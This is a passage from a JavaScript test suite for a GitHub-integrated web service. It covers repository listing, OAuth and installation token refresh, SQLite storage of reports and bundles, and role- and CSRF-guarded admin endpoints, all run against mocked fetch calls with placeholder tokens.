  assert.deepEqual(await listInstalledRepos({ ...config }, fetchImpl), [])
})

test('listUserRepos: paginates GET /user/repos, dedupes + sorts (read-only)', async t => {
  const calls = []
  const fetchImpl = (url, opts) => {
    const u = String(url)
    calls.push(`${opts?.method ?? 'GET'} ${u}`)
    assert.equal(new Headers(opts.headers).get('authorization'), 'Bearer utok')
    const page = new URL(u).searchParams.get('page')
    // Full first page (length === per_page) → a second page is fetched.
    if (page === '1') {
      return jsonResponse(Array.from({ length: 100 }, (_, i) => (
        { id: i + 1, full_name: `o/r${String(i).padStart(3, '0')}`, private: false, html_url: `https://github.com/o/r${i}` }
      )))
    }
    // Short second page → stop; re-sends r000 (dupe), a later name, + an
    // archived repo that must be excluded.
    if (page === '2') {
      return jsonResponse([
        { id: 201, full_name: 'o/zeta', private: false, html_url: 'https://github.com/o/zeta' },
        { id: 1, full_name: 'o/r000', private: true, html_url: 'https://github.com/o/r000' },
        { id: 202, full_name: 'o/old', private: false, archived: true, html_url: 'https://github.com/o/old' },
      ])
    }
    return jsonResponse([])
  }
  t.mock.method(globalThis, 'fetch', fetchImpl)
  const repos = await listUserRepos('utok')
  // 100 from page 1 + zeta from page 2; r000 deduped, o/old archived-skipped.
  assert.equal(repos.length, 101)
  assert.equal(repos[0].fullName, 'o/r000')
  assert.equal(repos.at(-1).fullName, 'o/zeta')
  assert.ok(!repos.some((r) => r.fullName === 'o/old'), 'archived repo excluded')
  assert.equal(repos.find((r) => r.fullName === 'o/r000').private, true) // last page wins
  // Stopped after the short 2nd page (no page 3); GET-only, no writes.
  assert.equal(calls.length, 2)
  assert.ok(calls.every((c) => c.startsWith('GET')))
})

test('db: selectRepo upserts (keeps added_at/by), listSelectedRepos reads, deselectRepo removes', async () => {
  const db = openSqliteManagedDb(':memory:')
  const uid = await db.upsertUser({ githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, 1000)
  await db.selectRepo({ repoId: 42, fullName: 'o/repo', private: true, installationId: 7, defaultBranch: 'main', htmlUrl: 'https://github.com/o/repo', addedBy: uid }, 2000)
  let rows = await db.listSelectedRepos()
  assert.deepEqual(rows, [{ repoId: 42, fullName: 'o/repo', private: true, installationId: 7, defaultBranch: 'main', cachedDefaultBranch: null, htmlUrl: 'https://github.com/o/repo', addedBy: uid, addedAt: 2000 }])
  // Re-select refreshes the mutable context (rename, now public, no install) but
  // keeps the original added_at (audit).
  await db.selectRepo({ repoId: 42, fullName: 'o/renamed', private: false, installationId: null, defaultBranch: 'dev', htmlUrl: 'https://github.com/o/renamed', addedBy: uid }, 5000)
  rows = await db.listSelectedRepos()
  assert.equal(rows.length, 1)
  assert.deepEqual([rows[0].fullName, rows[0].private, rows[0].installationId, rows[0].addedAt], ['o/renamed', false, null, 2000])
  assert.equal(await db.deselectRepo(42), true)
  assert.equal(await db.deselectRepo(42), false) // already gone → false
  assert.deepEqual(await db.listSelectedRepos(), [])
  await db.close()
})

test('collectRepos: merges public + private (install-tagged); tokenMissing without a user token', async t => {
  const pem = appKeyPair().privateKey.export({ type: 'pkcs1', format: 'pem' })
  const cfg = { ...config, githubAppId: '1', githubAppPrivateKey: pem, githubAppSlug: 'app' }
  const fetchImpl = (url) => {
    const u = String(url)
    if (u.includes('/user/repos')) return jsonResponse([{ id: 1, full_name: 'o/pub', private: false, default_branch: 'main', html_url: 'h' }])
    if (u.endsWith('/app/installations?per_page=100&page=1')) return jsonResponse([{ id: 9 }])
    if (u.includes('/access_tokens')) return jsonResponse({ token: 'tok' })
    if (u.includes('/installation/repositories')) return jsonResponse({ total_count: 1, repositories: [{ id: 2, full_name: 'o/priv', private: true, default_branch: 'release', html_url: 'h' }] })
    return jsonResponse({}, 404)
  }
  t.mock.method(globalThis, 'fetch', fetchImpl)
  const out = await collectRepos(cfg, 'user-token', fetchImpl)
  assert.equal(out.tokenMissing, false)
  // Both sources, sorted; private carries its installation id + default branch.
  assert.deepEqual(out.repositories.map((r) => [r.fullName, r.private, r.installationId, r.defaultBranch]),
    [['o/priv', true, 9, 'release'], ['o/pub', false, null, 'main']])
  // No user token → public skipped + tokenMissing, but private still lists.
  const noTok = await collectRepos(cfg, null, fetchImpl)
  assert.equal(noTok.tokenMissing, true)
  assert.deepEqual(noTok.repositories.map((r) => r.fullName), ['o/priv'])
})

test('repoAccessToken: installation id → installation token; null for public/unconfigured', async () => {
  const pem = appKeyPair().privateKey.export({ type: 'pkcs1', format: 'pem' })
  const cfg = { ...config, githubAppId: '1', githubAppPrivateKey: pem }
  const fetchImpl = (url, opts) => (String(url).includes('/app/installations/7/access_tokens') && opts?.method === 'POST'
    ? jsonResponse({ token: 'inst-tok' })
    : jsonResponse({}, 404))
  assert.equal(await repoAccessToken(cfg, 7, fetchImpl), 'inst-tok') // private repo → installation token
  assert.equal(await repoAccessToken(cfg, null, fetchImpl), null) // public repo → no token needed
  assert.equal(await repoAccessToken({ ...config }, 7, fetchImpl), null) // App not configured
})

test('refreshUserToken: posts grant_type=refresh_token, parses the new token set', async () => {
  const now = 1_700_000_000_000
  const fetchImpl = (url, opts) => {
    assert.match(String(url), /login\/oauth\/access_token/u)
    const sent = JSON.parse(opts.body)
    assert.equal(sent.grant_type, 'refresh_token')
    assert.equal(sent.refresh_token, 'r-old')
    return jsonResponse({ access_token: 'a-new', refresh_token: 'r-new', expires_in: 28800 })
  }
  const t = await refreshUserToken(config, 'r-old', now, fetchImpl)
  assert.deepEqual(t, { accessToken: 'a-new', refreshToken: 'r-new', expiresAt: now + 28800 * 1000 })
})

test('ensureUserAccessToken: valid passthrough, refresh when expired, null when unrefreshable', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const sess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  const me = (await readSession(config, db, cookiePair(sess.setCookie), now)).user

  // No token stored → null.
  assert.equal(await ensureUserAccessToken(config, db, me.id, now), null)

  // Valid (non-expiring) token → returned as-is, fetch never called.
  await db.setUserTokens(me.id, { accessToken: 'fresh', refreshToken: null, expiresAt: null })
  assert.equal(await ensureUserAccessToken(config, db, me.id, now, () => { throw new Error('no fetch') }), 'fresh')

  // Expired + refresh token → refreshed and re-persisted.
  await db.setUserTokens(me.id, { accessToken: 'old', refreshToken: 'r1', expiresAt: now - 1 })
  const refreshFetch = () => jsonResponse({ access_token: 'new', refresh_token: 'r2', expires_in: 3600 })
  assert.equal(await ensureUserAccessToken(config, db, me.id, now, refreshFetch), 'new')
  const stored = await db.getUserTokens(me.id)
  assert.deepEqual([stored.accessToken, stored.refreshToken, stored.expiresAt], ['new', 'r2', now + 3600 * 1000])

  // Expired with NO refresh token → null (caller prompts re-login).
  await db.setUserTokens(me.id, { accessToken: 'old2', refreshToken: null, expiresAt: now - 1 })
  assert.equal(await ensureUserAccessToken(config, db, me.id, now), null)
  await db.close()
})

test('ensureUserAccessToken: concurrent calls with an expired token share one refresh', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const sess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  const me = (await readSession(config, db, cookiePair(sess.setCookie), now)).user
  await db.setUserTokens(me.id, { accessToken: 'old', refreshToken: 'r1', expiresAt: now - 1 })

  // GitHub rotates refresh tokens: a spent one is refused with bad_refresh_token.
  const spent = new Set()
  let release
  const held = new Promise((resolve) => { release = resolve })
  const refreshFetch = async (_url, opts) => {
    const used = JSON.parse(opts.body).refresh_token
    if (spent.has(used)) return jsonResponse({ error: 'bad_refresh_token' })
    spent.add(used)
    await held
    return jsonResponse({ access_token: 'new', refresh_token: 'r2', expires_in: 28800 })
  }
  // Hold GitHub's answer until every call has found the token expired.
  const calls = [1, 2, 3].map(() => ensureUserAccessToken(config, db, me.id, now, refreshFetch))
  await setImmediate()
  release()
  assert.deepEqual(await Promise.all(calls), ['new', 'new', 'new'])
  assert.deepEqual([...spent], ['r1'])
  const stored = await db.getUserTokens(me.id)
  assert.deepEqual([stored.accessToken, stored.refreshToken], ['new', 'r2'])
  await db.close()
})

test('ensureUserAccessToken: a failed refresh returns a newer pair another instance stored, else null', async (t) => {
  const warning = t.mock.method(console, 'warn', () => {})
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const sess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  const me = (await readSession(config, db, cookiePair(sess.setCookie), now)).user
  const expired = { accessToken: 'old', refreshToken: 'r1', expiresAt: now - 1 }
  const theirs = { accessToken: 'theirs', refreshToken: 'r2', expiresAt: now + 28800 * 1000 }
  const refused = () => jsonResponse({ error: 'bad_refresh_token' })

  // Resolve a call, moving the mocked clock on while it waits: [token, ms waited].
  t.mock.timers.enable({ apis: ['setTimeout'] })
  const settle = async (fetchImpl) => {
    let done = false
    const call = ensureUserAccessToken(config, db, me.id, now, fetchImpl).finally(() => { done = true })
    let waited = 0
    for (; waited < 5000; waited += 50) {
      await setImmediate()
      if (done) break
      t.mock.timers.tick(50)
    }
    return [await call, waited]
  }

  // Another instance spent r1 first and stored what GitHub gave it.
  await db.setUserTokens(me.id, expired)
  const [first, firstWait] = await settle(async () => {
    await db.setUserTokens(me.id, theirs)
    return refused()
  })
  assert.deepEqual([first, (await db.getUserTokens(me.id)).refreshToken], ['theirs', 'r2'])
  assert.ok(firstWait < 100, `waited ${firstWait}ms`)

  // GitHub refused this instance before the other one stored its pair.
  await db.setUserTokens(me.id, expired)
  const [late, lateWait] = await settle(() => {
    setTimeout(() => { void db.setUserTokens(me.id, theirs) }, 250)
    return refused()
  })
  assert.equal(late, 'theirs')
  assert.ok(lateWait >= 300 && lateWait < 400, `waited ${lateWait}ms`)
  assert.equal(warning.mock.callCount(), 0)

  // Nothing newer stored within a second → null.
  await db.setUserTokens(me.id, expired)
  const [none, noneWait] = await settle(refused)
  assert.equal(none, null)
  assert.ok(noneWait >= 1000 && noneWait < 1100, `waited ${noneWait}ms`)

  // A different token stored, but expiring too → still null.
  const [stale] = await settle(async () => {
    await db.setUserTokens(me.id, { accessToken: 'theirs-old', refreshToken: 'r9', expiresAt: now + 30_000 })
    return refused()
  })
  assert.equal(stale, null)

  // GitHub unreachable, or the request's fetch aborted: nothing says the token
  // was spent, so no wait.
  await db.setUserTokens(me.id, expired)
  const [unreachable, unreachableWait] = await settle(() => Promise.reject(new Error('offline')))
  assert.equal(unreachable, null)
  assert.ok(unreachableWait < 100, `waited ${unreachableWait}ms`)
  assert.equal(warning.mock.callCount(), 3)
  await db.close()
})

test('handleCallback: persists the user token for later repo listing', async () => {
  const db = openSqliteManagedDb(':memory:')
  const state = 'tk'
  const now = 1_700_000_000_000
  const fetchImpl = makeFetch({
    token: { access_token: 'gho_user', refresh_token: 'ghr', expires_in: 28800 },
    user: { id: 5, login: 'tok', name: null, avatar_url: null },
  })
  const result = await handleCallback(new URLSearchParams({ code: 'c', state }), `dvstate=${state}`, { config, db, now, fetchImpl })
  const sessionCookie = result.setCookies.find((c) => c.startsWith('dvsid='))
  const s = await readSession(config, db, cookiePair(sessionCookie), now)
  const tokens = await db.getUserTokens(s.user.id)
  assert.deepEqual([tokens.accessToken, tokens.refreshToken, tokens.expiresAt], ['gho_user', 'ghr', now + 28800 * 1000])
  await db.close()
})

test('GET /api/admin/repositories: admin only; no stored token → tokenMissing', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const manageSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const noneSess = await createSession(config, db, { githubUserId: 3, login: 'cy', name: null, avatarUrl: null }, now + 2000)
  const bob = (await readSession(config, db, cookiePair(manageSess.setCookie), now)).user
  await db.setUserRole(bob.id, 'manage')

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore: fakeAvatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, body: '', ended: false,
      writeHead(c) { this.statusCode = c; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function get(cookie) {
    const res = mockRes()
    handler({ method: 'GET', url: '/api/admin/repositories', headers: cookie ? { cookie } : {} }, res)
    await pending
    return res
  }

  assert.equal((await get(null)).statusCode, 401)
  assert.equal((await get(cookiePair(noneSess.setCookie))).statusCode, 403) // 'none' role
  const asManage = await get(cookiePair(manageSess.setCookie))
  assert.equal(asManage.statusCode, 403)
  // No slug + no token persisted for this user → the tokenMissing response.
  const asAdmin = await get(cookiePair(adminSess.setCookie))
  assert.equal(asAdmin.statusCode, 200)
  assert.deepEqual(JSON.parse(asAdmin.body), { installUrl: null, repositories: [], tokenMissing: true })
  await db.close()
})

test('POST /api/admin/repositories/select: admin + CSRF; verifies access, persists, marks, deselects', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const noneSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const admin = (await readSession(config, db, cookiePair(adminSess.setCookie), now)).user
  // A non-expiring token so collectRepos can list the admin's public repos.
  await db.setUserTokens(admin.id, { accessToken: 'gho_x', refreshToken: null, expiresAt: null })

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore: fakeAvatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, body: '', ended: false,
      writeHead(c) { this.statusCode = c; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function post(cookie, csrf, payload) {
    const res = mockRes()
    const headers = { 'content-type': 'application/json' }
    if (cookie) headers.cookie = cookie
    if (csrf) headers['x-csrf-token'] = csrf
    const req = new Readable({ read() {} })
    req.method = 'POST'; req.url = '/api/admin/repositories/select'; req.headers = headers
    handler(req, res)
    req.push(JSON.stringify(payload)); req.push(null)
    await pending
    return res
  }
  async function get(cookie) {
    const res = mockRes()
    handler({ method: 'GET', url: '/api/admin/repositories', headers: { cookie } }, res)
    await pending
    return res
  }
  const aCk = cookiePair(adminSess.setCookie)

  // authz / CSRF / validation (no GitHub call reached)
  assert.equal((await post(cookiePair(noneSess.setCookie), noneSess.csrfToken, { repoId: 1, selected: true })).statusCode, 403) // 'none'
  assert.equal((await post(aCk, null, { repoId: 1, selected: true })).statusCode, 403) // CSRF missing
  assert.equal((await post(aCk, adminSess.csrfToken, { repoId: 'x', selected: true })).statusCode, 400) // bad repoId

  // Stub GitHub so collectRepos sees one reachable public repo (id 55).
  const realFetch = globalThis.fetch
  globalThis.fetch = (url) => (String(url).includes('/user/repos')
    ? jsonResponse([{ id: 55, full_name: 'o/pub', private: false, visibility: 'public', default_branch: 'main', html_url: 'https://github.com/o/pub' }])
    : jsonResponse({}, 404))
  try {
    assert.equal((await post(aCk, adminSess.csrfToken, { repoId: 999, selected: true })).statusCode, 404) // not reachable
    assert.equal((await post(aCk, adminSess.csrfToken, { repoId: 55, selected: true })).statusCode, 200)
    const stored = await db.listSelectedRepos()
    assert.deepEqual([stored.length, stored[0].fullName, stored[0].addedBy], [1, 'o/pub', admin.id])
    // The listing now flags it selected; a public repo (no installation) is not
    // installed, so the default "Manage repositories" tab filters it out.
    const listed = JSON.parse((await get(aCk)).body).repositories.find((r) => r.id === 55)
    assert.deepEqual([listed.selected, listed.installed], [true, false])
  } finally {
    globalThis.fetch = realFetch
  }

  // Deselect drops the row (no GitHub needed).
  assert.equal((await post(aCk, adminSess.csrfToken, { repoId: 55, selected: false })).statusCode, 200)
  assert.deepEqual(await db.listSelectedRepos(), [])
  await db.close()
})

test('db: reports — insert records metadata + attribution, list joins login, get reads, delete removes', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const uid = await db.upsertUser({ githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  const id = randomUUID()
  await db.insertReport({ id, filename: 'scan.json', contentType: 'application/json', byteSize: 42, sha256: 'h4sh', uploadedBy: uid, repoId: null, bundleId: null, bundleIntegrity: null, visible: true }, now)
  const hiddenId = randomUUID()
  await db.insertReport({ id: hiddenId, filename: 'hidden.json', contentType: 'application/json', byteSize: 3, sha256: 'hidden', uploadedBy: uid, repoId: null, bundleId: null, bundleIntegrity: null }, now)

  const list = await db.listReports()
  assert.equal(list.length, 2)
  assert.equal(list.find((report) => report.id === hiddenId).visible, false)
  const listedReport = list.find((report) => report.id === id)
  assert.deepEqual(
    [listedReport.id, listedReport.filename, listedReport.byteSize, listedReport.sha256, listedReport.uploadedByLogin, listedReport.uploadedAt],
    [id, 'scan.json', 42, 'h4sh', 'alice', now],
  )

  const rec = await db.getReport(id)
  assert.deepEqual([rec.filename, rec.contentType, rec.uploadedBy], ['scan.json', 'application/json', uid])
  assert.equal(await db.getReport(randomUUID()), null) // unknown id → null

  assert.equal(await db.deleteReport(id), true)
  assert.equal(await db.deleteReport(id), false) // already gone → false
  assert.deepEqual((await db.listReports()).map((report) => report.id), [hiddenId])
  assert.equal(await db.deleteReport(hiddenId), true)
  assert.deepEqual(await db.listReports(), [])
  await db.close()
})

test('db: uploader login is saved durably — the snapshot survives a removed uploader', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const uid = await db.upsertUser({ githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  // Normal upload (uploader present) → the list shows the login.
  await db.insertReport({ id: randomUUID(), filename: 'r.json', contentType: 'application/json', byteSize: 1, sha256: 'x', uploadedBy: uid, uploadedByLogin: 'alice', repoId: null, bundleId: null, bundleIntegrity: null, visible: true }, now)
  // A report whose uploader is already gone (uploaded_by NULL) keeps the durable
  // login snapshot — "who uploaded it" isn't lost.
  await db.insertReport({ id: randomUUID(), filename: 'g.json', contentType: 'application/json', byteSize: 1, sha256: 'y', uploadedBy: null, uploadedByLogin: 'ghost', repoId: null, bundleId: null, bundleIntegrity: null, visible: true }, now)
  assert.deepEqual((await db.listReports()).map((r) => [r.filename, r.uploadedByLogin]), [['g.json', 'ghost'], ['r.json', 'alice']])
  // Bundles snapshot the uploader the same way.
  await db.insertBundle({ id: randomUUID(), integrity: 'sha512-A', filename: 'a.map', kind: 'sourcemap', byteSize: 1, uploadedBy: null, uploadedByLogin: 'ghost', repoId: null }, now)
  assert.equal((await db.listBundles())[0].uploadedByLogin, 'ghost')
  await db.close()
})

test('GET /api/admin/reports: admin|manage only (401 unauth, 403 none, 200 admin|manage)', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const manageSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const noneSess = await createSession(config, db, { githubUserId: 3, login: 'cy', name: null, avatarUrl: null }, now + 2000)
  await db.setUserRole((await readSession(config, db, cookiePair(manageSess.setCookie), now)).user.id, 'manage')

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore: fakeAvatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, body: '', ended: false,
      writeHead(c) { this.statusCode = c; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function get(cookie) {
    const res = mockRes()
    handler({ method: 'GET', url: '/api/admin/reports', headers: cookie ? { cookie } : {} }, res)
    await pending
    return res
  }

  assert.equal((await get(null)).statusCode, 401)
  assert.equal((await get(cookiePair(noneSess.setCookie))).statusCode, 403)
  assert.equal((await get(cookiePair(manageSess.setCookie))).statusCode, 200)
  const ok = await get(cookiePair(adminSess.setCookie))
  assert.equal(ok.statusCode, 200)
  assert.deepEqual(JSON.parse(ok.body), { reports: [], maxBytes: config.maxReportBytes, repos: [], repoScopes: null })
  await db.close()
})

test('reports upload/download/delete: CSRF + role, sanitised filename, attribution, 413/400/404', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const noneSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const admin = (await readSession(config, db, cookiePair(adminSess.setCookie), now)).user
  // Small cap so the too-large path is cheap to exercise.
  const smallCap = { ...config, maxReportBytes: 64 }

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config: smallCap, db, avatarStore: fakeAvatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, headers: {}, body: '', ended: false,
      writeHead(c, h) { this.statusCode = c; if (h) this.headers = h; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function upload(cookie, csrf, body, extraHeaders = {}) {
    const res = mockRes()
    const headers = { 'content-type': 'application/json', ...extraHeaders }
    if (cookie) headers.cookie = cookie
    if (csrf) headers['x-csrf-token'] = csrf
    const req = new Readable({ read() {} })
    req.method = 'POST'; req.url = '/api/admin/reports'; req.headers = headers
    handler(req, res)
    if (body) req.push(body)
    req.push(null)
    await pending
    return res
  }
  async function send(method, url, cookie, csrf) {
    const res = mockRes()
    const headers = cookie ? { cookie } : {}
    if (csrf) headers['x-csrf-token'] = csrf
    handler({ method, url, headers }, res)
    await pending
    return res
  }
  const aCk = cookiePair(adminSess.setCookie)

  // authz / CSRF / validation (no bytes stored)
  assert.equal((await upload(cookiePair(noneSess.setCookie), noneSess.csrfToken, '{}')).statusCode, 403) // 'none'
  assert.equal((await upload(aCk, null, '{}')).statusCode, 403) // CSRF missing
  assert.equal((await upload(aCk, adminSess.csrfToken, '')).statusCode, 400) // empty body
  assert.equal((await upload(aCk, adminSess.csrfToken, 'x'.repeat(100))).statusCode, 413) // over the 64-byte cap

  // Upload succeeds; the filename header is URL-decoded + path-stripped.
  const up = await upload(aCk, adminSess.csrfToken, '{"findings":[]}', { 'x-report-filename': encodeURIComponent(`sub/dir/scan${String.fromCodePoint(0x7f)}.json`) })
  assert.equal(up.statusCode, 201)
  const { id, slug } = JSON.parse(up.body)
  assert.match(id, /^[0-9a-f-]{36}$/u)
  assert.equal(slug, id.split('-').at(-1))

  // It lists with the sanitised filename + uploader attribution.
  const listed = JSON.parse((await send('GET', '/api/admin/reports', aCk)).body).reports
  assert.equal(listed.length, 1)
  assert.deepEqual([listed[0].id, listed[0].filename, listed[0].uploadedByLogin], [id, 'sub_dir_scan.json', admin.login])

  // Download returns the stored bytes + recorded content-type + a filename.
  const dl = await send('GET', `/api/admin/reports/${id}`, aCk)
  assert.equal(dl.statusCode, 200)
  assert.equal(dl.body, '{"findings":[]}')
  assert.equal(dl.headers['content-type'], 'application/json')
  assert.match(dl.headers['content-disposition'], /filename="sub_dir_scan\.json"/u)
  assert.equal(dl.headers['x-content-type-options'], 'nosniff') // uploader content-type can't be sniffed inline
  assert.equal((await send('GET', `/api/admin/reports/${randomUUID()}`, aCk)).statusCode, 404) // unknown id

  // Delete needs CSRF; then the row is gone and a repeat 404s.
  assert.equal((await send('DELETE', `/api/admin/reports/${id}`, aCk, null)).statusCode, 403) // CSRF missing
  assert.equal((await send('DELETE', `/api/admin/reports/${id}`, aCk, adminSess.csrfToken)).statusCode, 200)
  assert.deepEqual(await db.listReports(), [])
  assert.equal((await send('DELETE', `/api/admin/reports/${id}`, aCk, adminSess.csrfToken)).statusCode, 404)
  await db.close()
})

test('db: bundles — insert/get/list/delete, integrity dedup-key, report link + FK null on delete', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const uid = await db.upsertUser({ githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: uid }, now)
  const bId = randomUUID()
  await db.insertBundle({ id: bId, integrity: 'sha512-AAA', filename: 'a.map', kind: 'sourcemap', byteSize: 10, uploadedBy: uid, repoId: 7 }, now)

  assert.equal((await db.getBundleByIntegrity('sha512-AAA')).id, bId)
  assert.equal((await db.getBundle(bId)).filename, 'a.map')
  assert.equal(await db.getBundleByIntegrity('sha512-NOPE'), null)
  const [bl] = await db.listBundles()
  assert.deepEqual([bl.filename, bl.kind, bl.uploadedByLogin, bl.repoFullName], ['a.map', 'sourcemap', 'alice', 'o/r'])

  // A report that declared this integrity before the bundle landed → link it now.
  const rId = randomUUID()
  await db.insertReport({ id: rId, filename: 'r.json', contentType: 'application/json', byteSize: 5, sha256: 'h', uploadedBy: uid, repoId: null, bundleId: null, bundleIntegrity: 'sha512-AAA', visible: true }, now)
  await db.linkReportsToBundle('sha512-AAA', bId)
  const [rl] = await db.listReports()
  assert.deepEqual([rl.bundleId, rl.bundleFilename, rl.bundleIntegrity], [bId, 'a.map', 'sha512-AAA'])

  // Deleting the bundle nulls the report's bundle_id (FK SET NULL) but keeps the
  // declared integrity, so a re-upload can re-link.
  assert.equal(await db.deleteBundle(bId), true)
  const [rl2] = await db.listReports()
  assert.deepEqual([rl2.bundleId, rl2.bundleFilename, rl2.bundleIntegrity], [null, null, 'sha512-AAA'])
  assert.equal(await db.deleteBundle(bId), false) // already gone
  await db.close()
})

// Shared HTTP harness for the bundle / link / report-triage tests: a handler
// over in-memory stores + an always-allow origin gate, with raw-body upload +
// plain send. Pass a reportStore when a fixture needs to seed report bytes.
function bundleHarness(db, cfg = config, reportStore = fakeBlobStore(), bundleStore = createBundleStore(fakeBlobStore(), fakeBlobStore())) {
  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config: cfg, db, avatarStore: fakeAvatarStore(), reportStore, bundleStore,
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return new class extends Writable {
      statusCode = 0
      headers = {}
      body = ''
      bytes = Buffer.alloc(0)
      ended = false
      writeHead(c, h) {
        for (const [name, value] of Object.entries(h ?? {})) validateHeaderValue(name, value)
        this.statusCode = c; if (h) this.headers = h; return this
      }
      _write(chunk, _encoding, callback) {
        this.body += chunk; this.bytes = Buffer.concat([this.bytes, chunk]); callback()
      }
      _final(callback) { this.ended = true; callback() }
      get headersSent() { return this.ended }
    }()
  }
  async function scopedAnnotation(url, cookie) {
    if (!/^\/api\/reports\/[^/]+\/(?:triage|comments|sources)/u.test(url) || url.includes('team=')) return url
    const session = await readSession(cfg, db, cookie, Date.now())
    if (!session || ['admin', 'manage'].includes(session.user.role)) return url
    const team = (await db.listTeamsForUser(session.user.id))[0]
    return team ? `${url}${url.includes('?') ? '&' : '?'}team=${team.id}` : url
  }
  async function upload(url, cookie, csrf, body, extraHeaders = {}) {
    const res = mockRes()
    const headers = { 'content-type': 'application/json', ...extraHeaders }
    if (cookie) headers.cookie = cookie
    if (csrf) headers['x-csrf-token'] = csrf
    url = await scopedAnnotation(url, cookie)
    const req = new Readable({ read() {} })
    req.method = 'POST'; req.url = url; req.headers = headers
    handler(req, res)
    if (body) req.push(body)
    req.push(null)
    await pending
    return res
  }
  async function send(method, url, cookie, csrf) {
    const res = mockRes()
    const headers = cookie ? { cookie } : {}
    if (csrf) headers['x-csrf-token'] = csrf
    url = await scopedAnnotation(url, cookie)
    handler({ method, url, headers }, res)
    await pending
    return res
  }
  return { upload, send }
}

for (const [kind, suffix, body] of [
  ['report', '.generic-md', '{"source":"markdown-generic","findings":[]}'],
  ['bundle', '.map', '{"version":3,"sources":[],"mappings":""}'],
]) {
  test(`${kind} downloads preserve Unicode filenames in safe response headers`, async t => {
    const db = openSqliteManagedDb(':memory:')
    t.after(() => db.close())
    const admin = await createSession(config, db, { githubUserId: 1, login: 'admin', name: null, avatarUrl: null }, Date.now())
    await db.setUserRole(admin.userId, 'admin')
    const { upload, send } = bundleHarness(db)
    const cookie = cookiePair(admin.setCookie), filename = `审计: 产品 🚀 "draft" (100%) 'v1' *${suffix}`
    const path = `/api/admin/${kind}s`
    const created = await upload(path, cookie, admin.csrfToken, body, { [`x-${kind}-filename`]: encodeURIComponent(filename) })
    assert.equal(created.statusCode, 201)
    const rec = JSON.parse(created.body)
    assert.equal(rec.filename, filename, 'stored names remain readable')
    const downloaded = await send('GET', `${path}/${rec.id}`, cookie)
    assert.equal(downloaded.statusCode, 200)
    assert.equal(kind === 'bundle' ? brotliDecompressSync(downloaded.bytes).toString() : downloaded.body, body)
    const header = downloaded.headers['content-disposition']
    assert.doesNotMatch(header, /[^\u0020-\u007E]/u, 'the entire header is ASCII')
    assert.match(header, /^attachment; filename="[^"\\]*"; filename\*=UTF-8''/u)
    const encoded = header.split("; filename*=UTF-8''")[1]
